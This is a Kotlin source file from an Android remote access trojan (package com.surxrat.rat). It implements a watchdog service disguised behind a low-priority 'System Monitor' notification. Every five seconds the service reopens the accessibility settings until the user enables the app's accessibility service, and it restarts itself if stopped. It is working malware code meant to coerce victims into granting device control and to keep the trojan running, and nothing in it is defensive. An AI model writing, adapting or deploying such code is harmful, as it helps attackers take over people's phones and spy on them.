package com.surxrat.rat

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.os.IBinder
import kotlin.concurrent.thread

class WatchdogService : Service() {
    @Volatile private var running = true

    override fun onStartCommand(i: Intent?, f: Int, id: Int): Int {
        startForeground(2, notif())
        thread {
            while (running) {
                try {
                    if (!isAccessibilityEnabled()) {
                        val i2 = Intent(android.provider.Settings.ACTION_ACCESSIBILITY_SETTINGS)
                        i2.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        startActivity(i2)
                    }
                } catch (_: Exception) {}
                Thread.sleep(5000)
            }
        }
        return START_STICKY
    }

    private fun isAccessibilityEnabled(): Boolean {
        val am = getSystemService(ACCESSIBILITY_SERVICE) as android.view.accessibility.AccessibilityManager
        val list = am.getEnabledAccessibilityServiceList(
            android.accessibilityservice.AccessibilityServiceInfo.FEEDBACK_ALL_MASK)
        return list.any { it.resolveInfo.serviceInfo.packageName == packageName }
    }

    private fun notif(): Notification {
        val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        nm.createNotificationChannel(NotificationChannel("wd", "Watchdog", NotificationManager.IMPORTANCE_MIN))
        return Notification.Builder(this, "wd")
            .setContentTitle("System Monitor").setContentText("Active")
            .setSmallIcon(android.R.drawable.stat_notify_sync).build()
    }

    override fun onDestroy() { running = false; super.onDestroy() }
    override fun onBind(i: Intent?): IBinder? = null
}